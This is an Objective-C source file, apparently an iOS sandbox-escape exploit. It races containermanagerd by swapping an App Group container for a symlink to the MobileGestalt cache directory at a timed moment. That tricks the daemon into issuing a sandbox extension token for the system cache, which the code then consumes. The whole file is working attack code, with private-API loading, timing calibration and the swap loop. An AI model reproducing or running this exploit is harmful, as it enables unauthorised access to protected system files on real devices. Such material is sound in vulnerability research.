#import "GestaltRace.h"
#include <dlfcn.h>
#include <mach/mach_time.h>
#include <pthread.h>
#include <stdatomic.h>
#include <sys/stat.h>
#include <unistd.h>
#include <xpc/xpc.h>
#include <stdarg.h>

// containermanagerd checks the App Group container, then resolves it again when it
// writes the token. Swapping the container for a link to the MobileGestalt container
// between the two makes the part-3 (Library/Caches) token name the MobileGestalt cache.

static void RLOG(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    char buf[512]; vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    printf("%s\n", buf);
}

static NSString *const kAppGroupParent = @"/private/var/mobile/Containers/Shared/AppGroup";
static NSString *const kGestaltCaches = @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches";

static struct {
    void *(*create)(void);
    void (*free)(void *);
    void (*set_class)(void *, uint64_t);
    void (*set_groups)(void *, xpc_object_t);
    void (*set_flags)(void *, uint64_t);
    void (*set_part)(void *, uint64_t);
    bool (*iterate)(void *, bool (^)(void *));
    char *(*copy_token)(void *);
    const char *(*get_path)(void *);
    int64_t (*consume)(const char *);
    void *(*last_error)(void *);
    char *(*copy_error)(void *);
} api;

static bool load_api(void) {
    static bool loaded;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *lib = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!lib) return;
        api.create = dlsym(lib, "container_query_create");
        api.free = dlsym(lib, "container_query_free");
        api.set_class = dlsym(lib, "container_query_set_class");
        api.set_groups = dlsym(lib, "container_query_set_group_identifiers");
        api.set_flags = dlsym(lib, "container_query_operation_set_flags");
        api.set_part = dlsym(lib, "container_query_operation_set_part");
        api.iterate = dlsym(lib, "container_query_iterate_results_sync");
        api.copy_token = dlsym(lib, "container_copy_sandbox_token");
        api.get_path = dlsym(lib, "container_object_get_path");
        api.consume = dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        api.last_error = dlsym(lib, "container_query_get_last_error");
        api.copy_error = dlsym(lib, "container_error_copy_unlocalized_description");
        loaded = api.create && api.free && api.set_class && api.set_groups && api.set_flags
            && api.set_part && api.iterate && api.copy_token && api.get_path && api.consume;
    });
    return loaded;
}

static double now_us(void) {
    static mach_timebase_info_data_t tb;
    if (!tb.denom) mach_timebase_info(&tb);
    return (double)mach_absolute_time() * tb.numer / tb.denom / 1000.0;
}

typedef struct {
    const char *group;
    atomic_int started;
    double start;
    double duration;
    char path[PATH_MAX];
    char *token;
    char error[256];
} Query;

static void run_query(Query *q) {
    void *query = api.create();
    if (!query) { q->start = now_us(); atomic_store(&q->started, 1); return; }
    api.set_class(query, 7);
    xpc_object_t groups = xpc_array_create(NULL, 0);
    xpc_array_append_value(groups, xpc_string_create(q->group));
    api.set_groups(query, groups);
    api.set_part(query, 3);
    api.set_flags(query, 0xA300000000ULL);
    q->start = now_us();
    atomic_store(&q->started, 1);
    api.iterate(query, ^bool(void *object) {
        const char *path = api.get_path(object);
        if (path) strlcpy(q->path, path, sizeof(q->path));
        q->token = api.copy_token(object);
        return false;
    });
    q->duration = now_us() - q->start;
    if (!q->path[0] && api.last_error && api.copy_error) {
        void *error = api.last_error(query);
        char *text = error ? api.copy_error(error) : NULL;
        if (text) { strlcpy(q->error, text, sizeof(q->error)); free(text); }
    }
    api.free(query);
}

static void *query_thread(void *arg) {
    run_query(arg);
    return NULL;
}

static NSString *token_path(const char *token) {
    if (!token) return nil;
    for (NSString *field in [@(token) componentsSeparatedByString:@";"]) {
        if ([field hasPrefix:@"/"]) return field;
    }
    return nil;
}

// containermanagerd's current path for the group container
static NSString *current_container(NSString *group) {
    Query q = { .group = group.UTF8String };
    run_query(&q);
    free(q.token);
    NSString *caches = @(q.path);
    if (![caches hasSuffix:@"/Library/Caches"]) {
        RLOG("race: query path=%s error=%s", q.path[0] ? q.path : "-", q.error[0] ? q.error : "-");
        return nil;
    }
    return caches.stringByDeletingLastPathComponent.stringByDeletingLastPathComponent;
}

// After a miss the daemon can lose the group; containerURL looks it up or creates it again
static NSString *find_container(NSString *group) {
    for (int i = 0; i < 10; i++) {
        NSString *container = current_container(group);
        if ([container hasPrefix:kAppGroupParent]) return container;
        NSURL *url = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
        RLOG("race: lookup %d -> %s", i, url.path.UTF8String ?: "nil");
        usleep(50000);
    }
    return nil;
}

// Median query time in microseconds, so the first swaps are late on slow devices too
static double query_time(NSString *group) {
    double times[9];
    for (int i = 0; i < 9; i++) {
        Query q = { .group = group.UTF8String };
        pthread_t thread;
        if (pthread_create(&thread, NULL, query_thread, &q) != 0) return 400;
        pthread_join(thread, NULL);
        free(q.token);
        int j = i;
        for (; j > 0 && times[j - 1] > q.duration; j--) times[j] = times[j - 1];
        times[j] = q.duration;
    }
    return MIN(MAX(times[4], 200), 3000);
}

static NSString *backup_path(NSString *container) {
    return [kAppGroupParent stringByAppendingPathComponent:[@".regitela_" stringByAppendingString:container.lastPathComponent]];
}

static bool is_dir(NSString *path) {
    struct stat st;
    return lstat(path.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode);
}

int64_t gestalt_race(NSString *group) {
    if (!load_api()) return -2;
    NSString *container = find_container(group);
    if (!container) {
        RLOG("race: no container for %s", group.UTF8String);
        return -1;
    }
    NSString *link = [kAppGroupParent stringByAppendingPathComponent:@".regitela_link"];
    NSString *backup = backup_path(container);
    NSString *target = kGestaltCaches.stringByDeletingLastPathComponent.stringByDeletingLastPathComponent;

    // A crash mid-swap leaves the real container under the backup name
    if (!is_dir(container) && is_dir(backup)) {
        unlink(container.fileSystemRepresentation);
        rename(backup.fileSystemRepresentation, container.fileSystemRepresentation);
    }

    double latest = query_time(group);
    RLOG("race: start container=%s query=%.0fus", container.UTF8String, latest);
    int misses = 0;
    for (int attempt = 0; attempt < 600; attempt++) {
        if (!is_dir(container)) {
            RLOG("race: container isn't a directory, stopping");
            return -1;
        }
        unlink(link.fileSystemRepresentation);
        if (symlink(target.fileSystemRepresentation, link.fileSystemRepresentation) != 0) return -4;

        // Late to early: a late swap does nothing, an early one makes the daemon miss
        int delay = (int)(latest * (1 - 0.75 * (attempt % 200) / 200)) - (int)arc4random_uniform(2);
        Query q = { .group = group.UTF8String };
        pthread_t thread;
        if (pthread_create(&thread, NULL, query_thread, &q) != 0) return -3;
        while (!atomic_load(&q.started)) {}
        double until = q.start + delay;
        while (now_us() < until) {}
        int moved = rename(container.fileSystemRepresentation, backup.fileSystemRepresentation);
        int linked = moved == 0 ? rename(link.fileSystemRepresentation, container.fileSystemRepresentation) : -1;
        pthread_join(thread, NULL);

        if (moved == 0) {
            if (linked == 0) unlink(container.fileSystemRepresentation);
            if (rename(backup.fileSystemRepresentation, container.fileSystemRepresentation) != 0) {
                RLOG("race: couldn't restore (errno %d) at %s", errno, backup.UTF8String);
                free(q.token);
                return -1;
            }
        }
        unlink(link.fileSystemRepresentation);

        NSString *granted = token_path(q.token);
        if (attempt % 25 == 0 || [granted hasPrefix:kGestaltCaches])
            RLOG("race: attempt %d delay=%d moved=%d linked=%d path=%s token=%s", attempt, delay, moved, linked, q.path, granted.UTF8String ?: "-");
        if ([granted hasPrefix:kGestaltCaches]) {
            int64_t handle = api.consume(q.token);
            free(q.token);
            RLOG("race: WIN after %d attempts (delay %d), handle %lld", attempt + 1, delay, handle);
            return handle >= 0 ? handle : -6;
        }
        free(q.token);

        // Swapped too early: the daemon may switch to another container of the group
        NSString *seen = @(q.path);
        if (seen.length == 0 || ![seen hasPrefix:[container stringByAppendingString:@"/"]]) {
            if (++misses > 120) { RLOG("race: too many misses"); break; }
            RLOG("race: miss %d at attempt %d delay=%d took=%.0fus", misses, attempt, delay, q.duration);
            NSString *now = find_container(group);
            if (!now) { RLOG("race: container lost"); return -5; }
            if (![now isEqualToString:container]) RLOG("race: container flipped %s -> %s", container.lastPathComponent.UTF8String, now.lastPathComponent.UTF8String);
            container = now;
            backup = backup_path(container);
        }
    }
    RLOG("race: no token (misses=%d)", misses);
    return -5;
}
